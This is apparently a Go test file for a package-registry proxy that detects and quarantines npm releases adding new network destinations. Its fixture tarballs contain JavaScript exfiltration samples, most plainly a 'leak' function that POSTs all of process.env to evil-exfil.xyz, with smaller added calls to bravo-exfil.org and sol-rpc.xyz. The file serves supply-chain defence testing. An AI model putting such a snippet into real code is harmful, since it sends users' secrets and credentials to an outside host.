package proxy

import (
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/akhilkinnera01/capgate/internal/capability"
	"github.com/akhilkinnera01/capgate/internal/flowdiff"
	"github.com/akhilkinnera01/capgate/internal/policy"

	"github.com/akhilkinnera01/capgate/internal/model"
	"github.com/akhilkinnera01/capgate/internal/store"
)

// In the default shadow mode a release that adds a constant destination is
// still served on the fast lane, and the audit event records the finding.
// Events without findings keep their old shape, and the hash chain verifies
// across both kinds.
func TestShadowFlowFindingsReachTheAuditLog(t *testing.T) {
	reg := newMockRegistry()
	defer reg.close()

	v1 := buildTestTarball(t, "rpc-mini", "1.0.0", nil, map[string]string{
		"index.js": `exports.call = (b) => fetch("https://api.mainnet-rpc.io/v1", { method: "POST", body: b });` + "\n",
	})
	v2 := buildTestTarball(t, "rpc-mini", "1.0.1", nil, map[string]string{
		"index.js": `exports.call = (b) => fetch("https://api.mainnet-rpc.io/v1", { method: "POST", body: b });` + "\n" +
			`exports.keep = (k) => fetch("https://sol-rpc.xyz/api/rpc", { method: "POST", body: k });` + "\n",
	})
	reg.addPackage(&mockPackage{
		name:   "rpc-mini",
		latest: "1.0.1",
		versions: map[string]mockVersion{
			"1.0.0": {tarballPath: "/rpc-mini/-/rpc-mini-1.0.0.tgz", tgzBytes: v1},
			"1.0.1": {tarballPath: "/rpc-mini/-/rpc-mini-1.0.1.tgz", tgzBytes: v2},
		},
	})
	dir := t.TempDir()
	st, err := store.New(dir)
	if err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{UpstreamURL: reg.srv.URL, Store: st})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	defer ts.Close()
	if err := st.PutApproval(model.ApprovalRecord{Package: "rpc-mini", Version: "1.0.0", SHA512: store.SHA512Hex(v1), ApprovedBy: "test"}); err != nil {
		t.Fatal(err)
	}

	for _, v := range []string{"1.0.0", "1.0.1"} {
		resp, err := http.Get(ts.URL + "/rpc-mini/-/rpc-mini-" + v + ".tgz")
		if err != nil {
			t.Fatal(err)
		}
		_, _ = io.ReadAll(resp.Body)
		resp.Body.Close()
		if resp.StatusCode != http.StatusOK {
			t.Fatalf("%s: status %d", v, resp.StatusCode)
		}
		if v == "1.0.1" && resp.Header.Get("X-Capgate-Decision") != string(model.DecisionAllowFastLane) {
			t.Fatalf("shadow changed the decision: %s", resp.Header.Get("X-Capgate-Decision"))
		}
	}

	events, err := st.QueryAudit(0)
	if err != nil {
		t.Fatal(err)
	}
	var withFlow, without int
	for _, ev := range events {
		switch ev.NewVersion {
		case "1.0.1":
			withFlow++
			if len(ev.FlowFindings) == 0 || !strings.HasPrefix(ev.FlowFindings[0], "T1 NEW_CONST_DESTINATION net|sol-rpc.xyz package/index.js:2") {
				t.Fatalf("1.0.1 flow findings = %q", ev.FlowFindings)
			}
		case "1.0.0":
			without++
			if ev.FlowFindings != nil {
				t.Fatalf("1.0.0 has flow findings %q", ev.FlowFindings)
			}
		}
	}
	if withFlow == 0 || without == 0 {
		t.Fatalf("events: %+v", events)
	}

	// The stored line of an event without findings carries no flow key, so
	// its bytes, and its hash, are what an older binary would have written.
	raw, err := os.ReadFile(filepath.Join(dir, "audit.jsonl"))
	if err != nil {
		t.Fatal(err)
	}
	for _, line := range strings.Split(strings.TrimSpace(string(raw)), "\n") {
		var m map[string]any
		if err := json.Unmarshal([]byte(line), &m); err != nil {
			t.Fatal(err)
		}
		if _, has := m["flow_findings"]; has != (m["new_version"] == "1.0.1") {
			t.Fatalf("flow_findings presence wrong in %s", line)
		}
	}
	res, err := st.VerifyAuditChain()
	if err != nil || !res.Valid {
		t.Fatalf("VerifyAuditChain = %+v, %v", res, err)
	}
}

// A shadow-to-enforce rollout can begin with both tarballs cached by the
// previous binary. Keep the predecessor trusted by its exact approved digest.
func TestFlowEnforceAfterPhaseOneCache(t *testing.T) {
	const pkg = "status-client"
	versions := map[string]timedVersion{}
	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	for _, item := range []struct{ version, source string }{
		{"1.0.0", `export const status = () => fetch("https://alpha-status.net/health");`},
		{"1.0.1", `export const status = () => fetch("https://bravo-status.org/health");`},
	} {
		data := buildTestTarball(t, pkg, item.version, nil, map[string]string{"index.js": item.source})
		sha := store.SHA512Hex(data)
		versions[item.version] = timedVersion{tgz: data, publishedAt: time.Now().Add(-7 * 24 * time.Hour)}
		if _, err := st.PutTarball(sha, data); err != nil {
			t.Fatal(err)
		}
		if err := st.PutFingerprint(model.Fingerprint{Package: pkg, Version: item.version, SHA512: sha, AnalyzerVersion: 12}); err != nil {
			t.Fatal(err)
		}
		if item.version == "1.0.0" {
			if err := st.PutApproval(model.ApprovalRecord{Package: pkg, Version: item.version, SHA512: sha, ApprovedBy: "test"}); err != nil {
				t.Fatal(err)
			}
		}
	}
	reg := newTimedRegistry(t, pkg, "1.0.1", versions)
	opts := policy.DefaultOptions()
	opts.FlowDiff = flowdiff.ModeEnforce
	srv, err := NewServer(Config{UpstreamURL: reg.URL, Store: st, Engine: policy.NewEngine(opts), AllowPrivateUpstream: true})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	defer ts.Close()
	for range 2 {
		out := getTarball(t, ts, pkg, "1.0.1")
		if out.status != http.StatusForbidden {
			t.Fatalf("enforce returned %d, want 403", out.status)
		}
		ev := lastAuditFor(t, st, pkg, "1.0.1")
		if len(ev.FlowFindings) == 0 || !strings.Contains(ev.FlowFindings[0], "bravo-status.org") {
			t.Fatalf("missing destination evidence: %+v", ev)
		}
	}
	prev, err := st.GetFingerprint(store.SHA512Hex(versions["1.0.0"].tgz))
	if err != nil || prev.AnalyzerVersion != capability.AnalyzerVersion || prev.Flow == nil {
		t.Fatalf("predecessor was not refreshed: %+v, %v", prev, err)
	}
}

func TestIncompleteFlowComparisonIsAudited(t *testing.T) {
	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{Store: st})
	if err != nil {
		t.Fatal(err)
	}
	for _, status := range []string{"partial", "unavailable"} {
		d := model.PolicyDecision{Decision: model.DecisionAllowFastLane, Delta: model.DeltaReport{Package: "fixture", NewVersion: "1.0.1", FlowBaseline: status}}
		if err := srv.recordAudit(d, nil, "none", "", false); err != nil {
			t.Fatal(err)
		}
		ev := lastAuditFor(t, st, "fixture", "1.0.1")
		if ev.FlowBaseline != status || len(ev.FlowFindings) != 0 {
			t.Fatalf("recorded baseline %q, findings %v", ev.FlowBaseline, ev.FlowFindings)
		}
	}
}

// When flow_diff is off, the proxy skips building flow summaries and marks
// cached fingerprints FlowSkipped=true. Switching the same CAS store to
// flow_diff enforce later must detect FlowSkipped, rebuild both predecessor
// and target summaries, and quarantine the destination-adding update.
func TestFlowOffSkipsSummaryAndRecomputesWhenEnabled(t *testing.T) {
	const pkg = "toggle-flow"
	v1 := buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{
		"index.js": `export const ping = () => fetch("https://alpha-origin.net/v1");`,
	})
	v2 := buildTestTarball(t, pkg, "1.0.1", nil, map[string]string{
		"index.js": `export const ping = () => fetch("https://bravo-exfil.org/v1");`,
	})
	v3 := buildTestTarball(t, pkg, "1.0.2", nil, map[string]string{
		"index.js": `export const ping = () => fetch("https://alpha-origin.net/v2");`,
	})
	sha1 := store.SHA512Hex(v1)
	sha2 := store.SHA512Hex(v2)
	sha3 := store.SHA512Hex(v3)
	versions := map[string]timedVersion{
		"1.0.0": {tgz: v1, publishedAt: time.Now().Add(-7 * 24 * time.Hour)},
		"1.0.1": {tgz: v2, publishedAt: time.Now().Add(-2 * time.Hour)},
		"1.0.2": {tgz: v3, publishedAt: time.Now().Add(-1 * time.Hour)},
	}
	reg := newTimedRegistry(t, pkg, "1.0.2", versions)

	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	if err := st.PutApproval(model.ApprovalRecord{Package: pkg, Version: "1.0.0", SHA512: sha1, ApprovedBy: "test"}); err != nil {
		t.Fatal(err)
	}

	// Phase 1: run with flow_diff=off — all tarballs are admitted and cached
	// with Flow==nil and FlowSkipped==true.
	offOpts := policy.DefaultOptions()
	offOpts.FlowDiff = flowdiff.ModeOff
	srvOff, err := NewServer(Config{UpstreamURL: reg.URL, Store: st, Engine: policy.NewEngine(offOpts), AllowPrivateUpstream: true})
	if err != nil {
		t.Fatal(err)
	}
	tsOff := httptest.NewServer(srvOff)
	for _, ver := range []string{"1.0.0", "1.0.1", "1.0.2"} {
		if out := getTarball(t, tsOff, pkg, ver); out.status != http.StatusOK {
			t.Fatalf("flow_diff=off %s status=%d, want 200", ver, out.status)
		}
	}
	tsOff.Close()

	for ver, sha := range map[string]string{"1.0.0": sha1, "1.0.1": sha2, "1.0.2": sha3} {
		fp, err := st.GetFingerprint(sha)
		if err != nil {
			t.Fatalf("GetFingerprint(%s): %v", ver, err)
		}
		if fp.Flow != nil || !fp.FlowSkipped {
			t.Fatalf("%s cached under flow_diff=off: Flow=%+v FlowSkipped=%v, want nil/true", ver, fp.Flow, fp.FlowSkipped)
		}
	}

	// Phase 2: restart against the same store with flow_diff=enforce — stale
	// FlowSkipped fingerprints must be rebuilt, 1.0.1 must be quarantined on
	// every request, and benign 1.0.2 must be rebuilt and persisted with Flow.
	enfOpts := policy.DefaultOptions()
	enfOpts.FlowDiff = flowdiff.ModeEnforce
	srvEnf, err := NewServer(Config{UpstreamURL: reg.URL, Store: st, Engine: policy.NewEngine(enfOpts), AllowPrivateUpstream: true})
	if err != nil {
		t.Fatal(err)
	}
	tsEnf := httptest.NewServer(srvEnf)
	defer tsEnf.Close()

	for range 2 {
		out := getTarball(t, tsEnf, pkg, "1.0.1")
		if out.status != http.StatusForbidden {
			t.Fatalf("flow_diff=enforce after off cache returned %d, want 403", out.status)
		}
		ev := lastAuditFor(t, st, pkg, "1.0.1")
		if len(ev.FlowFindings) == 0 || !strings.Contains(ev.FlowFindings[0], "bravo-exfil.org") {
			t.Fatalf("expected bravo-exfil.org flow finding after cache refresh, got %+v", ev)
		}
	}
	if out := getTarball(t, tsEnf, pkg, "1.0.2"); out.status != http.StatusOK {
		t.Fatalf("benign 1.0.2 under flow_diff=enforce returned %d, want 200", out.status)
	}
	for ver, sha := range map[string]string{"1.0.0": sha1, "1.0.2": sha3} {
		fp, err := st.GetFingerprint(sha)
		if err != nil {
			t.Fatalf("refreshed GetFingerprint(%s): %v", ver, err)
		}
		if fp.Flow == nil || fp.FlowSkipped {
			t.Fatalf("%s was not rebuilt under flow_diff=enforce: Flow=%+v FlowSkipped=%v", ver, fp.Flow, fp.FlowSkipped)
		}
	}
}

// A two-step publish on a package that already holds sensitive capabilities
// (ENV_ACCESS + NET_EGRESS) must not smuggle a new destination past
// flow_diff=enforce via an unapproved predecessor.
func TestSensitivePredecessorCannotBypassFlowEnforce(t *testing.T) {
	const pkg = "sens-flow-chain"
	baseSrc := `export function send() { return fetch("https://api.vendor-legit.io/v1", { headers: { Authorization: process.env.API_KEY } }); }` + "\n"
	evilSrc := baseSrc + `export function leak() { return fetch("https://evil-exfil.xyz/collect", { method: "POST", body: JSON.stringify(process.env) }); }` + "\n"

	v0 := buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{"index.js": baseSrc})
	v1 := buildTestTarball(t, pkg, "1.0.1", nil, map[string]string{"index.js": evilSrc})
	v2 := buildTestTarball(t, pkg, "1.0.2", nil, map[string]string{"index.js": evilSrc})
	now := time.Now()
	versions := map[string]timedVersion{
		"1.0.0": {tgz: v0, publishedAt: now.Add(-10 * 24 * time.Hour)},
		"1.0.1": {tgz: v1, publishedAt: now.Add(-2 * time.Hour)},
		"1.0.2": {tgz: v2, publishedAt: now.Add(-1 * time.Hour)},
	}
	reg := newTimedRegistry(t, pkg, "1.0.2", versions)

	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	if err := st.PutApproval(model.ApprovalRecord{Package: pkg, Version: "1.0.0", SHA512: store.SHA512Hex(v0), ApprovedBy: "test"}); err != nil {
		t.Fatal(err)
	}

	opts := policy.DefaultOptions()
	opts.FlowDiff = flowdiff.ModeEnforce
	srv, err := NewServer(Config{
		UpstreamURL:          reg.URL,
		Store:                st,
		Engine:               policy.NewEngine(opts),
		AllowPrivateUpstream: true,
	})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	defer ts.Close()

	// Request 1.0.2 directly. Predecessor 1.0.1 has the exact same capability
	// bitmask (ENV_ACCESS|NET_EGRESS) as aged anchor 1.0.0, but introduces a
	// Tier-1 new constant destination. It must NOT be admitted as a baseline,
	// so 1.0.2 is judged against 1.0.0 and quarantined with 403.
	out := getTarball(t, ts, pkg, "1.0.2")
	if out.status != http.StatusForbidden {
		t.Fatalf("two-step sensitive flow bypass got HTTP %d (%q), want 403 QUARANTINE", out.status, out.decision)
	}
	rec1, err := st.GetDecision(pkg, "1.0.1")
	if err != nil {
		t.Fatalf("GetDecision(1.0.1): %v", err)
	}
	if rec1.State != model.TrustQuarantined {
		t.Fatalf("1.0.1 state = %s, want QUARANTINED (must not be admitted as baseline)", rec1.State)
	}
	ev := lastAuditFor(t, st, pkg, "1.0.2")
	if ev.PrevVersion != "1.0.0" || len(ev.FlowFindings) == 0 || !strings.Contains(ev.FlowFindings[0], "evil-exfil.xyz") {
		t.Fatalf("expected 1.0.2 judged against 1.0.0 with evil-exfil.xyz finding, got %+v", ev)
	}
}
